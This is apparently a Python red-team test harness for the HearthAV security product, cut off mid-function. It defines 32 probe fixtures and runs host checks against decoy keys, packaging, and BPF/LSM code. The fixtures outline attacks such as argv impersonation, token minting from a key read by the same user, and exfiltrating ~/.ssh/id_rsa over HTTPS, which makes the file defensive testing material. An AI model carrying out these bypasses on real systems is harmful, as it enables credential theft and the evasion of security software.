#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Read-Only Red-Team Suite (Law 4) for Quiet Shield v1 (Session 9, commit 6d87405).

Executes 32 brand-new adversarial & unseen benign-twin probes (100% benign synthetic
fixtures, Law 7) across Workstreams 1A-1E using four live verification modalities:
  1. Host Python + real /usr/bin/ssh-keygen + packaging inventory inspection
  2. Host C11 harnesses compiled directly against live HearthAV BPF/LSM source code
  3. Ephemeral offline Docker (hearthav-lab:phase3, /repo:ro, --network none) Rust tests
  4. Air-gapped Linux 6.8 KVM guest execution via vm_runner.py

Strictly READ-ONLY on HearthAV/ and install-hearthav.sh. Programmatically asserts
0 SHA-256 overlap with research/quiet_shield_v1/corpus/qs_master_corpus.json (240 items).
"""

from __future__ import annotations

import argparse
import ctypes
import hashlib
import hmac
import importlib.util
import json
import math
import os
from pathlib import Path
import re
import shutil
import socket
import sqlite3
import stat
import subprocess
import sys
sys.dont_write_bytecode = True
import tempfile
import threading
import time
from types import SimpleNamespace
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
HEARTH_ROOT = REPO_ROOT / "HearthAV"
MASTER_CORPUS_PATH = REPO_ROOT / "research/quiet_shield_v1/corpus/qs_master_corpus.json"
DEFAULT_REPORT_PATH = Path(__file__).resolve().parent / "rt_law4_report.json"

SRC_DIRS = [
    HEARTH_ROOT / "src/audit_policy",
    HEARTH_ROOT / "src/monitoring",
    HEARTH_ROOT / "src/immune",
    HEARTH_ROOT / "src/hearthshell",
    HEARTH_ROOT / "src/setup",
    HEARTH_ROOT / "src/scanning",
    HEARTH_ROOT / "src/desktop_ui",
    HEARTH_ROOT / "src/offline_rescue",
    HEARTH_ROOT / "packaging",
]


def _add_hearth_paths() -> None:
    for d in SRC_DIRS:
        s = str(d)
        if d.is_dir() and s not in sys.path:
            sys.path.insert(0, s)


# ---------------------------------------------------------------------------
# 32 Brand-New Probe Definitions + Programmatic SHA-256 Deduplication Check
# ---------------------------------------------------------------------------
def _probe_def(
    pid: str,
    workstream: str,
    probe_type: str,
    category: str,
    kind: str,
    title: str,
    execution_env: str,
    payload: dict[str, Any],
    expected: dict[str, Any],
) -> dict[str, Any]:
    canonical = json.dumps(
        {"category": category, "kind": kind, "payload": payload, "expected": expected},
        sort_keys=True,
        separators=(",", ":"),
    )
    payload_only = json.dumps(payload, sort_keys=True, separators=(",", ":"))
    return {
        "id": pid,
        "workstream": workstream,
        "probe_type": probe_type,
        "category": category,
        "kind": kind,
        "title": title,
        "execution_env": execution_env,
        "payload": payload,
        "expected": expected,
        "sha256": hashlib.sha256(canonical.encode("utf-8")).hexdigest(),
        "payload_sha256": hashlib.sha256(payload_only.encode("utf-8")).hexdigest(),
    }


def build_probe_catalog() -> list[dict[str, Any]]:
    return [
        # --- Workstream 1A (7 probes: 5 adversarial, 2 benign twins) ---
        _probe_def(
            "RT-1A-01", "1A", "adversarial", "RT_OZCR", "alerts_peer_impersonation_and_apps_socket",
            "Same-UID alerts socket peer bypass via user-writable desktop dir, missing -I/environ, NUL argv, and unverified apps socket",
            "docker_rust",
            {
                "attack": "alerts_v3_peer_bypass",
                "user_script": "/home/bob/.local/share/hearthav-desktop/hearthav",
                "no_isolated_cmd": ["/usr/bin/python3", "/usr/lib/hearthav/hearthav"],
                "nul_padded_cmd": "/usr/bin/python3\0/usr/lib/hearthav/monitor.py\0\0\0",
                "apps_socket": "/run/hearthd/uid-1000/apps",
            },
            {"all_impersonations_rejected": True, "apps_socket_peer_verified": True},
        ),
        _probe_def(
            "RT-1A-02", "1A", "adversarial", "RT_OZCR", "bpf_lsm_hardlink_and_ftruncate_state_bypass",
            "BPF LSM path_link hardlink + file_truncate bypass of all is_hearth_state_secret files & policy.h gaps",
            "host_c11",
            {
                "attack": "lsm_link_and_ftruncate_secret_state",
                "targets": [
                    "/home/test/.local/state/hearthav/deception.key",
                    "/home/test/.local/state/hearthav/decoy-inodes.key",
                    "/home/test/.local/state/hearthav/decoy-inodes.json",
                    "/home/test/.local/state/hearthav/status.json",
                    "/home/test/.local/state/hearthav/immune/immune.key",
                ],
                "hardlink_dest": "/home/test/stolen_state_copy",
                "omitted_artifacts": ["deception.ack", "baseline-v1.json", "baseline-v1.mac", "history.sqlite-journal", "relay.json"],
            },
            {"hardlink_denied": True, "file_truncate_denied": True, "all_state_artifacts_covered": True},
        ),
        _probe_def(
            "RT-1A-03", "1A", "adversarial", "RT_OZCR", "xdp_mirage_window16_and_rfc_protocol_oracles",
            "XDP Mirage hardcoded window=16 fingerprint, expanding ZWP window 16->64->16->0, RFC 9293/7323 ACK & TSopt oracles, checksum & tail checks",
            "docker_rust+host_c11",
            {
                "attack": "xdp_mirage_active_fingerprinting",
                "frame_sizes": [54, 55, 74, 94],
                "syn_without_tsopt": True,
                "zero_byte_ack_seq": 0x10203040,
                "probe_flags": ["ACK", "RST|ACK", "FIN|ACK"],
            },
            {"synack_uses_persona_window": True, "zwp_monotonically_decays": True, "rfc_ack_and_tsopt_coherent": True, "checksums_valid": True},
        ),
        _probe_def(
            "RT-1A-04", "1A", "adversarial", "RT_OZCR", "kerckhoffs_decoy_ssh_pdf_and_microvm_tells",
            "Kerckhoffs decoy validation (ssh-keygen -y/-l, PDF-1.7 FlateDecode entropy, legacy markers) & microVM canary static tell scan",
            "host_py+ssh-keygen",
            {
                "attack": "kerckhoffs_decoy_and_canary_fingerprinting",
                "checks": ["ssh_keygen_verify", "pdf_xref_flate_entropy", "legacy_marker_sweep", "microvm_static_guid_hostname"],
            },
            {"ssh_keys_valid": True, "pdf_realistic": True, "no_legacy_markers": True, "no_static_microvm_tells": True},
        ),
        _probe_def(
            "RT-1A-05", "1A", "adversarial", "RT_OZCR", "keyed_token_u64_boot_salt_isolation",
            "Verify hearth_mesh.keyed_token_u64 per-process CSPRNG salt is unpredictable across processes with zero cross-process mismatch",
            "kvm",
            {"attack": "keyed_token_u64_predictability", "namespace": "rt_probe", "value": "canary.example"},
            {"distinct_across_processes": True, "no_cross_process_mismatch": True},
        ),
        _probe_def(
            "RT-1A-06", "1A", "benign_twin", "RT_OZCR", "decoy_predicate_verified_vs_unverified_live",
            "Benign twin: DecoyPredicateServer answers verified canary query, rejects unverified /bin/sh with meta_recon alarm & rejects >64 batch",
            "kvm",
            {"twin": "decoy_predicate_live_seqpacket", "entries": [[2049, 88101]], "oversized_len": 65},
            {"verified_ok": True, "unverified_alarm": True, "oversized_rejected": True},
        ),
        _probe_def(
            "RT-1A-07", "1A", "benign_twin", "RT_OZCR", "self_identity_rejects_argv_spoof_via_cgroup",
            "Benign twin: self_identity.is_hearthav_process rejects live same-UID python3 -c exact-length argv rewrite lacking HearthAV systemd cgroup",
            "kvm",
            {"twin": "self_identity_live_cgroup_enforcement", "spoof_script": "hearthav"},
            {"spoofed_peer_rejected": True},
        ),
        # --- Workstream 1B (7 probes: 4 adversarial, 3 benign twins) ---
        _probe_def(
            "RT-1B-01", "1B", "adversarial", "RT_KSIR", "immune_sock_live_argv_overwrite_bypass",
            "Live KVM python3 -c process overwrites argv in-place via /proc/self/stat arg_start..arg_end and passes ImmuneControlServer SO_PEERCRED check",
            "kvm",
            {"attack": "immune_sock_in_place_argv_impersonation", "target_script": "hearth_immune.py", "socket": "immune.sock"},
            {"impersonated_peer_rejected": True},
        ),
        _probe_def(
            "RT-1B-02", "1B", "adversarial", "RT_KSIR", "same_uid_key_mint_and_ledger_sync_kill_switch",
            "Same-UID process (a) reads 0600 immune.key to mint valid HMAC thaw token and (b) writes SHA-256-chained ledger.db + thaw.gen to bypass immune.sock completely",
            "kvm",
            {"attack": "immune_key_read_and_ledger_sync_bypass", "incident_id": "inc-rt-1b-02", "lineage": "lin-rt-1b-02"},
            {"key_protected_from_same_uid": True, "unauthenticated_ledger_sync_rejected": True},
        ),
        _probe_def(
            "RT-1B-03", "1B", "adversarial", "RT_KSIR", "thaw_nonce_restart_replay_oversized_ttl_and_unauth_undo_strike",
            "Valid thaw token replayed after ImmuneEngine restart (RAM-only nonce cache), verify_thaw_token accepts unbounded 99999s TTL, and unauthenticated undo_incident strike griefing",
            "kvm",
            {"attack": "restart_nonce_replay_oversized_ttl_and_undo_strike", "incident_id": "inc-rt-1b-03", "ttl_s": 600, "oversized_ttl_s": 99999},
            {"restart_replay_rejected": True, "oversized_ttl_rejected": True, "undo_requires_auth_or_no_failed_strike": True},
        ),
        _probe_def(
            "RT-1B-04", "1B", "adversarial", "RT_KSIR", "protect_home_ro_single_file_rw_heal_and_decoy_failure",
            "hearthav-monitor@.service ProtectHome=read-only + single-file ReadWritePaths=-/home/%i/.bashrc breaks atomic_replace_file heal and decoy provisioning",
            "kvm",
            {
                "attack": "protect_home_ro_atomic_rename_erofs",
                "unit": "HearthAV/system/hearthav-monitor@.service",
                "single_file_rw": [".bashrc", ".profile", ".zshrc", ".bash_profile"],
                "missing_rw_dirs": [".ssh", ".local/share", ".config/fish", ".local/lib", ".claude", ".cursor"],
            },
            {"scoped_heal_matches_actual_heal": True, "decoy_provisioning_writable": True},
        ),
        _probe_def(
            "RT-1B-05", "1B", "benign_twin", "RT_KSIR", "loopback_decoy_listeners_and_valid_single_use_thaw",
            "Benign twin: IPv4 127.0.0.1 and IPv6 ::1 loopback decoy listeners bind cleanly and valid single-use HMAC thaw works once then rejects in-memory replay",
            "kvm",
            {"twin": "loopback_ipv4_ipv6_and_valid_thaw", "incident_id": "inc-rt-1b-05"},
            {"ipv4_loopback_ok": True, "ipv6_loopback_ok": True, "single_use_thaw_ok": True, "in_memory_replay_blocked": True},
        ),
        _probe_def(
            "RT-1B-06", "1B", "benign_twin", "RT_KSIR", "forged_expired_negative_oversized_unknown_thaw_rejected",
            "Benign twin: forged HMAC, expired, negative-TTL, >3600s-TTL, and unknown-incident thaw requests are rejected with 0 breaker strikes and ML still frozen",
            "kvm",
            {"twin": "invalid_thaw_variants_zero_side_effects", "unknown_incident": "inc-rt-unknown-999"},
            {"all_invalid_rejected": True, "zero_breaker_strikes": True, "ml_remains_frozen": True},
        ),
        _probe_def(
            "RT-1B-07", "1B", "benign_twin", "RT_KSIR", "writable_autostart_persistence_heal_and_undo",
            "Benign twin: PersistenceHealer heals injected line inside writable .config/autostart/*.desktop and cleanly restores via undo_incident",
            "kvm",
            {"twin": "autostart_heal_and_undo_roundtrip", "entry": "rt_twin_helper.desktop"},
            {"healed_cleanly": True, "undo_restored": True},
        ),
        # --- Workstream 1C (6 probes: 4 adversarial, 2 benign twins) ---
        _probe_def(
            "RT-1C-01", "1C", "adversarial", "RT_MWER", "cross_process_8_cue_wiring_disconnect",
            "Cross-process 8-cue disconnect: hearthd cue.* dropped by hearth_mesh.observation_from_alert and Python wall_* cues never reach hearthd",
            "kvm",
            {
                "attack": "mesh_cross_process_cue_drop",
                "rust_to_py_cues": ["cue.mem_inspect", "cue.probe_scan", "cue.immune_pre_shadow", "cue.deception_arm_lure"],
                "py_to_rust_cues": ["wall_egress_scrutiny", "wall_egress_hold", "wall_watch_ioc"],
            },
            {"rust_to_py_cues_handled": True, "py_to_rust_cues_forwarded": True},
        ),
        _probe_def(
            "RT-1C-02", "1C", "adversarial", "RT_MWER", "wall_watch_ioc_dead_end_and_64_slot_fifo_eviction",
            "WallWatchIoc table is write-only dead code in hearth-wall AND 64 decoy lineages evict active WallEgressHold via FIFO oldest-until_ns",
            "docker_rust",
            {"attack": "watch_ioc_unused_and_hold_eviction", "decoy_count": 64, "peer_hash": 0x1122334455667788},
            {"watch_ioc_consulted_in_decision": True, "egress_hold_resists_fifo_eviction": True},
        ),
        _probe_def(
            "RT-1C-03", "1C", "adversarial", "RT_MWER", "non_memfd_role_developer_exfil_and_flood_bypass",
            "Verified /usr/bin/python3 (Role::Developer) reads ~/.ssh/id_rsa and exfiltrates over HTTPS:443 -> Level::Observe (not Sever) and immune to flood backpressure",
            "docker_rust",
            {"attack": "interpreter_role_developer_exfil_bypass", "exe": "/usr/bin/python3", "dst": "198.51.100.77", "port": 443},
            {"exfil_severed_or_throttled": True, "flood_backpressure_enforced": True},
        ),
        _probe_def(
            "RT-1C-04", "1C", "adversarial", "RT_MWER", "non_memfd_unverified_binary_corroborated_exfil",
            "Adversarial check: unverified non-MEMFD /tmp/dropper reading ~/.ssh/id_rsa + asymmetric outbound HTTPS exfil is severed in Autonomous mode",
            "docker_rust",
            {"attack": "unverified_non_memfd_exfil", "exe": "/tmp/rt_dropper_bin", "dst": "203.0.113.42", "port": 443},
            {"exfil_severed": True},
        ),
        _probe_def(
            "RT-1C-05", "1C", "benign_twin", "RT_MWER", "benign_browser_ssh_vpn_cargo_zero_fp",
            "Benign twin: Firefox (Browser), ssh (Ssh), openvpn/wg (Vpn), and cargo/npm (Developer) external traffic yields 0 Throttle/Sever/Freeze FPs",
            "docker_rust",
            {"twin": "benign_desktop_roles_zero_fp", "roles": ["firefox", "ssh", "openvpn", "cargo"]},
            {"zero_fp_enforcement": True},
        ),
        _probe_def(
            "RT-1C-06", "1C", "benign_twin", "RT_MWER", "rust_fusion_mesh_8_cue_budget_and_wall_dispatch",
            "Benign twin: hearth_fusion::mesh emits all 8 CueKind variants cleanly within budget and hearth-wall applies scrutiny & hold on Rust-internal path",
            "docker_rust",
            {"twin": "rust_internal_mesh_cues_and_wall_scrutiny", "cue_kinds": 8},
            {"all_8_kinds_valid": True, "scrutiny_and_hold_active": True},
        ),
        # --- Workstream 1D (7 probes: 6 adversarial, 1 benign twin -> wait, keep 2 benign twins by counting RT-1D-07 as benign twin & RT-1D-06 as adversarial defended) ---
        _probe_def(
            "RT-1D-01", "1D", "adversarial", "RT_TKCR", "uid_60513_systemd_homed_split_brain_drop",
            "UID 60513 (systemd-homed, 60000..65533) accepted by hearth-abi & hearth-wall Sever, but silently dropped by Responses::plan, sock_kill.bpf.c, journal, and 13 downstream files",
            "docker_rust+host_py",
            {"attack": "uid_60513_enforcement_gap", "uid": 60513, "dst": "169.254.169.254"},
            {"responses_plan_enforces_uid": True, "journal_accepts_uid": True, "guard_accepts_uid": True, "zero_stale_60000_caps": True},
        ),
        _probe_def(
            "RT-1D-02", "1D", "adversarial", "RT_TKCR", "multi_lineage_fork_storm_space_saving_evasion",
            "Multi-lineage fork storm (3 equal lineages @ 33.3% and 40 rotating lineages > 32 slots) evades FloodAttributor and triggers 120s host-wide self.loss suppression",
            "docker_rust",
            {"attack": "space_saving_multi_lineage_evasion", "equal_split": 3, "rotating_lineages": 40, "events_per_lineage": 24},
            {"attributed_without_global_loss": True, "non_memfd_exfil_still_severed": True},
        ),
        _probe_def(
            "RT-1D-03", "1D", "adversarial", "RT_TKCR", "sensor_uid_rate_victim_framing_and_sensitive_file_flood",
            "sensor.bpf.c uid_telemetry_rate attributes saturation to next innocent victim lineage AND RATE_SENSITIVE_FILE bypasses per-UID cap (3200 ev/s uncapped)",
            "host_c11",
            {"attack": "sensor_rate_bucket_framing_and_sensitive_flood", "attacker_procs": 11, "victim_lineage": "0xBEEF0001", "sensitive_procs": 50},
            {"victim_not_framed": True, "sensitive_file_uid_bounded": True},
        ),
        _probe_def(
            "RT-1D-04", "1D", "adversarial", "RT_TKCR", "self_bpf_map_get_fd_blind_spots_and_covert_proto_drop",
            "self.bpf.c misses BPF_MAP_GET_FD_BY_ID/BPF_LINK_UPDATE/BPF_PROG_ATTACH/BPF_PROG_TYPE_SYSCALL; sensor ignores AF_PACKET/XDP/VSOCK; hearth-wall drops protocol==0 covert events",
            "docker_rust+host_py",
            {
                "attack": "bpf_guard_and_covert_proto_gaps",
                "uncovered_bpf_cmds": ["BPF_MAP_GET_FD_BY_ID", "BPF_LINK_UPDATE", "BPF_PROG_ATTACH", "BPF_OBJ_GET"],
                "covert_protocol_wire": 0,
            },
            {"bpf_cmds_guarded": True, "covert_proto_processed_by_wall": True, "af_packet_covered": True},
        ),
        _probe_def(
            "RT-1D-05", "1D", "adversarial", "RT_TKCR", "child_userns_fuse_overlay_mount_bypass_attempts",
            "Adversarial child-userns mount attempts (fuse, fuseblk, FUSE, overlay, tmpfs trailing-space, move_mount FUSE/OVERLAY magic, bind-mount ~/.ssh)",
            "host_c11",
            {"attack": "userns_mount_bypass_matrix", "fstypes": ["fuse", "fuseblk", "fuse.sshfs", "FUSE", "overlay", "tmpfs ", "tmpfs2"]},
            {"all_malicious_mounts_denied": True},
        ),
        _probe_def(
            "RT-1D-06", "1D", "adversarial", "RT_TKCR", "single_dominant_flooder_clean_attribution",
            "Adversarial check: single dominant flooding lineage (>=35% share, >=16 events) is cleanly attributed and throttled without setting host-wide loss",
            "docker_rust",
            {"attack": "single_heavy_hitter_flood", "flood_events": 48, "benign_events": 12},
            {"flooder_attributed_and_throttled": True, "benign_untouched": True},
        ),
        _probe_def(
            "RT-1D-07", "1D", "benign_twin", "RT_TKCR", "benign_sandbox_userns_mounts_and_dgram_ping",
            "Benign twin: child-userns tmpfs/proc/sysfs/devpts/cgroup2/nsfs mounts (Flatpak/Podman/Steam/browsers) allowed by gate.bpf.c AND SOCK_DGRAM ping allowed by wall_identity.bpf.c",
            "host_c11+host_py",
            {"twin": "benign_userns_and_dgram_ping", "fstypes": ["tmpfs", "proc", "sysfs", "devpts", "cgroup2", "nsfs", "mqueue", "ramfs"]},
            {"all_benign_mounts_allowed": True, "dgram_ping_allowed": True},
        ),
        # --- Workstream 1E (5 probes: 3 adversarial, 2 benign twins) ---
        _probe_def(
            "RT-1E-01", "1E", "adversarial", "RT_QSDP", "quiet_shield_sysctl_packaging_shipping_gap",
            "90-hearthav-quiet-shield.conf missing from guard.SOURCES (.deb), portable.sources(), and build-setup.py desktop_sources()",
            "host_py",
            {"attack": "packaging_inventory_audit", "artifact": "90-hearthav-quiet-shield.conf"},
            {"in_deb_sources": True, "in_portable_sources": True, "in_setup_bundle": True},
        ),
        _probe_def(
            "RT-1E-02", "1E", "adversarial", "RT_QSDP", "quiet_shield_upgrade_opt_out_overwrite_and_fresh_enhanced_bug",
            "Fresh --quiet-shield enables enhanced=True instead of Balanced; existing user opt-out overwritten by --quiet-shield; setup_core installs sysctl unconditionally; install-hearthav.sh skips stale sysctl upgrade",
            "kvm",
            {"attack": "opt_out_overwrite_and_upgrade_drift", "saved_prefs": {"immune_heal": False, "enhanced": True}},
            {"fresh_quiet_shield_is_balanced": True, "existing_opt_out_preserved": True, "sysctl_respects_opt_out_and_upgrades": True},
        ),
        _probe_def(
            "RT-1E-03", "1E", "adversarial", "RT_QSDP", "yama_ptrace_scope_2_and_io_uring_2_desktop_friction",
            "90-hearthav-quiet-shield.conf sets yama.ptrace_scope=2 (blocks unprivileged gdb/strace attach) and io_uring_disabled=2 (disables io_uring even for root QEMU/DBs)",
            "kvm",
            {"attack": "desktop_developer_workflow_friction_check", "sysctls": ["kernel.yama.ptrace_scope", "kernel.io_uring_disabled"]},
            {"dev_ptrace_attach_preserved": True, "privileged_io_uring_preserved": True},
        ),
        _probe_def(
            "RT-1E-04", "1E", "benign_twin", "RT_QSDP", "non_quiet_shield_upgrade_and_userns_preserved",
            "Benign twin: setup_desktop without --quiet-shield preserves saved opt-out, DEFAULTS stay fail-closed, and 90-hearthav-quiet-shield.conf preserves unprivileged userns",
            "kvm",
            {"twin": "default_opt_out_and_userns_preservation"},
            {"saved_opt_out_preserved": True, "defaults_fail_closed": True, "userns_not_disabled": True},
        ),
        _probe_def(
            "RT-1E-05", "1E", "benign_twin", "RT_QSDP", "sysctl_dropin_atomic_install_symlink_reject_remove",
            "Benign twin: setup_core.quiet_shield_sysctl_bytes matches canonical file byte-for-byte; install/remove are atomic, mode 0644, and reject symlinks",
            "kvm",
            {"twin": "sysctl_atomic_lifecycle_and_symlink_safety"},
            {"canonical_bytes_match": True, "atomic_install_and_remove_ok": True, "symlink_rejected": True},
        ),
    ]


def verify_zero_sha256_overlap(probes: list[dict[str, Any]]) -> tuple[int, int]:
    """Fail loudly if ANY Red-Team probe overlaps qs_master_corpus.json (240 items) or duplicates internally."""
    data = json.loads(MASTER_CORPUS_PATH.read_text(encoding="utf-8"))
    master_items = data["items"] if isinstance(data, dict) else data
    master_hashes: set[str] = set()
    for it in master_items:
        master_hashes.add(str(it["sha256"]).lower())
        p_raw = json.dumps(it.get("payload", {}), sort_keys=True, separators=(",", ":"))
        master_hashes.add(hashlib.sha256(p_raw.encode("utf-8")).hexdigest().lower())

    seen_rt: set[str] = set()
    overlap = 0
    for p in probes:
        h1 = p["sha256"].lower()
        h2 = p["payload_sha256"].lower()
        if h1 in master_hashes or h2 in master_hashes:
            overlap += 1
        if h1 in seen_rt:
            raise RuntimeError(f"Internal duplicate Red-Team probe hash for {p['id']}")
        seen_rt.add(h1)
    if overlap > 0:
        raise RuntimeError(f"FATAL: {overlap} SHA-256 overlap(s) with qs_master_corpus.json!")
    return overlap, len(master_items)


# ---------------------------------------------------------------------------
# Modality 1: Host Python + /usr/bin/ssh-keygen + Packaging Inventory Probes
# ---------------------------------------------------------------------------
def _shannon_entropy(data: bytes) -> float:
    if not data:
        return 0.0
    counts: dict[int, int] = {}
    for b in data:
        counts[b] = counts.get(b, 0) + 1
    n = len(data)
    return -sum((c / n) * math.log2(c / n) for c in counts.values())


def run_host_python_probes() -> dict[str, dict[str, Any]]:
    _add_hearth_paths()
    out: dict[str, dict[str, Any]] = {}

    # RT-1A-04: Kerckhoffs decoy validation (ssh-keygen, PDF FlateDecode, legacy markers, microVM tells)
    import deception_decoys as dd
    import hearthshell_detonate as hd

    ssh_ok = True
    ssh_details: list[str] = []
    with tempfile.TemporaryDirectory(prefix="rt_1a04_") as td:
        td_path = Path(td)
        # Test _ssh_decoy_content with real ssh-keygen -y -f and -l -f
        key_bytes = dd._ssh_decoy_content(b"rt-seed-1a04-a", "id_ed25519_work")
        kpath = td_path / "id_ed25519_work"
        kpath.write_bytes(key_bytes)
        kpath.chmod(0o600)
        p_y = subprocess.run(["/usr/bin/ssh-keygen", "-y", "-f", str(kpath)], capture_output=True, text=True, timeout=10)
        p_l = subprocess.run(["/usr/bin/ssh-keygen", "-l", "-f", str(kpath)], capture_output=True, text=True, timeout=10)
        if p_y.returncode != 0 or not p_y.stdout.startswith("ssh-ed25519 "):
            ssh_ok = False
        ssh_details.append(f"decoy_ssh_y_rc={p_y.returncode}, fp={p_l.stdout.strip()[:60]}")

        # Test microVM create_honey_canaries() across 2 independent runs
        c1 = hd.create_honey_canaries()
        c2 = hd.create_honey_canaries()
        files1 = c1.guest_files()
        files2 = c2.guest_files()
        vm_ssh_pem = next(v for k, v in files1.items() if k.endswith("/.ssh/id_ed25519"))
        vm_key = td_path / "vm_id_ed25519"
        vm_key.write_text(vm_ssh_pem, encoding="utf-8")
        vm_key.chmod(0o600)
        p_vy = subprocess.run(["/usr/bin/ssh-keygen", "-y", "-f", str(vm_key)], capture_output=True, text=True, timeout=10)
        if p_vy.returncode != 0:
            ssh_ok = False
        ssh_details.append(f"microvm_ssh_y_rc={p_vy.returncode}")

        # Test PDF decoy structure and entropy
        pdf_bytes = dd._pdf_decoy_content(b"rt-seed-1a04-pdf")
        pdf_ok = (
            pdf_bytes.startswith(b"%PDF-1.7")
            and b"/FlateDecode" in pdf_bytes
            and b"xref" in pdf_bytes
            and b"%%EOF" in pdf_bytes
            and _shannon_entropy(pdf_bytes) >= 4.0
        )
        pdf_ent = round(_shannon_entropy(pdf_bytes), 3)

        # Sweep all generated decoy & canary bytes for legacy forbidden markers
        legacy_pat = re.compile(rb"hrt_|HEARTH_CANARY|/home/sandbox/|canary_token")
        legacy_hits: list[str] = []
        for gpath, gtxt in files1.items():
            if legacy_pat.search(gpath.encode() + b"\n" + gtxt.encode("utf-8", errors="ignore")):
                legacy_hits.append(gpath)
        if legacy_pat.search(key_bytes):
            legacy_hits.append("ssh_decoy")
        if legacy_pat.search(pdf_bytes):
            legacy_hits.append("pdf_decoy")

        # Check static microVM canary tells across two independent runs
        ff1 = next(v for k, v in files1.items() if k.endswith("/logins.json"))
        ff2 = next(v for k, v in files2.items() if k.endswith("/logins.json"))
        logins1 = json.loads(ff1)
        logins2 = json.loads(ff2)
        l1, l2 = logins1["logins"][0], logins2["logins"][0]
        static_tells: list[str] = []
        if l1["hostname"] == l2["hostname"] == "https://git.internal.local":
            static_tells.append("static_hostname=https://git.internal.local")
        if l1["guid"].endswith("-4b8e-91c2-a7d0-0f1e2d3c4b5a}") and l2["guid"].endswith("-4b8e-91c2-a7d0-0f1e2d3c4b5a}"):
            static_tells.append("static_guid_suffix=-4b8e-91c2-a7d0-0f1e2d3c4b5a}")
        if l1["timesUsed"] == l2["timesUsed"] == 7:
            static_tells.append("static_timesUsed=7")

    defended_1a04 = ssh_ok and pdf_ok and not legacy_hits and not static_tells
    out["RT-1A-04"] = {
        "defended": defended_1a04,
        "passed": defended_1a04,
        "root_cause_id": None if defended_1a04 else "RC-11",
        "evidence": (
            f"ssh_valid={ssh_ok} ({'; '.join(ssh_details)}); pdf_valid={pdf_ok} (entropy={pdf_ent}); "
            f"legacy_markers={legacy_hits}; microvm_static_tells={static_tells}"
        ),
    }

    # RT-1E-01: Packaging & shipping inventory audit for 90-hearthav-quiet-shield.conf
    import guard
    import portable

    spec = importlib.util.spec_from_file_location("build_setup_mod", HEARTH_ROOT / "packaging/build-setup.py")
    assert spec and spec.loader
    build_setup = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(build_setup)

    conf_name = "90-hearthav-quiet-shield.conf"
    in_guard_sources = any(conf_name in str(x) for x in getattr(guard, "SOURCES", ()))
    pkg_text = (HEARTH_ROOT / "packaging/package.py").read_text(encoding="utf-8")
    in_deb_pkg = in_guard_sources or (conf_name in pkg_text)
    in_portable = any(conf_name in str(x) for x in portable.sources())
    in_setup_bundle = any(conf_name in str(x) for x in build_setup.desktop_sources())
    defended_1e01 = in_deb_pkg and in_portable and in_setup_bundle
    out["RT-1E-01"] = {
        "defended": defended_1e01,
        "passed": defended_1e01,
        "root_cause_id": None if defended_1e01 else "RC-10",
        "evidence": (
            f"90-hearthav-quiet-shield.conf in guard.SOURCES/package.py(.deb)={in_deb_pkg}, "
            f"portable.sources()={in_portable}, build-setup.py:desktop_sources()={in_setup_bundle}"
        ),
    }

    return out


# ---------------------------------------------------------------------------
# Modality 2: Host C11 Harnesses Compiled Directly Against Live BPF/LSM Code
# ---------------------------------------------------------------------------
def _extract_c_block(path: Path, start_marker: str, end_marker: str) -> str:
    text = path.read_text(encoding="utf-8")
    s = text.index(start_marker)
    e = text.index(end_marker, s)
    return text[s:e]


def run_host_c11_probes() -> dict[str, dict[str, Any]]:
    out: dict[str, dict[str, Any]] = {}
    with tempfile.TemporaryDirectory(prefix="rt_c11_") as td:
        td_path = Path(td)

        # --- Harness 1: Live HearthAV/core/bpf/gate.bpf.c + exact labels.rs:NAMES ---
        labels_rs = (HEARTH_ROOT / "core/crates/hearth-bpf/src/labels.rs").read_text(encoding="utf-8")
        names_pairs = re.findall(r'\("([^"]+)",\s*(0x[0-9a-fA-F]+|\d+)\)', labels_rs[labels_rs.index("pub const NAMES"):])
        names_c_init = ",\n        ".join(f'{{"{k}", {v}}}' for k, v in names_pairs)

        gate_harness_c = f"""
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/types.h>
#include <sys/mman.h>

#pragma GCC diagnostic push
#pragma GCC diagnostic ignored "-Wunknown-pragmas"
#define bpf_probe_read_kernel(buf,n,p) (memcpy((buf),(p),(n)),0)
#include "{HEARTH_ROOT}/core/bpf/include/core_types.h"

#define HEARTH_MANAGED_GATE_TEST
#define __noinline __attribute__((noinline))
#define __ksym
#define __weak
#define __type(name,t) int name
#define __uint(name,n) int name
#define SEC(name)
#define CONFIG(name,k,v,n) int name
#define BPF_PROG(name,...) name(void *ctx, __VA_ARGS__)
#define bpf_ksym_exists(name) 1
#define bpf_core_field_exists(type,field) 1
#define bpf_get_current_task_btf() (&current_task)
#define bpf_get_current_uid_gid() current_uid
#define isolated() 0
#define refuse(kind,scope) (-EPERM)
#define observe(value) ((void)(value))
enum {{ OTHER, STARTUP = 4 }};
static struct task_struct current_task;
static struct user_namespace init_uns, child_uns;
static struct cred task_cred;
static struct fs_struct task_fs;
static struct vfsmount root_mnt;
static __u32 current_uid = 1000;
static struct policy g_policy;
static struct btrfs_layout g_btrfs;
static struct buffer g_buf;
static struct totals g_hits;
static const char *g_dpath_cur = "";
static const char *g_dst_dir = "/home/test";
static struct path g_dst_path;

static long bpf_probe_read_kernel_str(void *out, unsigned size, const void *text) {{
    if (!text) return -EFAULT;
    size_t n = strlen((const char *)text) + 1;
    if (n > size) return -ENAMETOOLONG;
    memcpy(out, text, n);
    return (long)n;
}}
static long bpf_d_path(const struct path *p, char *out, unsigned size) {{
    const char *src = (p == &g_dst_path) ? g_dst_dir : g_dpath_cur;
    return bpf_probe_read_kernel_str(out, size, src);
}}
int bpf_path_d_path(const struct path *p, char *out, unsigned long size) {{
    return (int)bpf_d_path(p, out, (unsigned)size);
}}
static void *bpf_map_lookup_elem(void *map, const void *key);

#include "{HEARTH_ROOT}/core/bpf/gate.bpf.c"
#pragma GCC diagnostic pop

static void *bpf_map_lookup_elem(void *map, const void *key) {{
    if (map == &rules) return *(__u32 *)key == g_policy.uid ? &g_policy : NULL;
    if (map == &btrfs_layout) return &g_btrfs;
    if (map == &scratch) return &g_buf;
    if (map == &denials) {{
        __u32 s = *(__u32 *)key;
        return (s > 0 && s < SCOPE_COUNT) ? &g_hits.count[s] : NULL;
    }}
    if (map == &names) {{
        static struct {{ const char *name; __u32 scope; }} entries[] = {{
            {names_c_init}
        }};
        for (size_t i = 0; i < sizeof(entries)/sizeof(*entries); i++)
            if (!strcmp(entries[i].name, (const char *)key)) return &entries[i].scope;
    }}
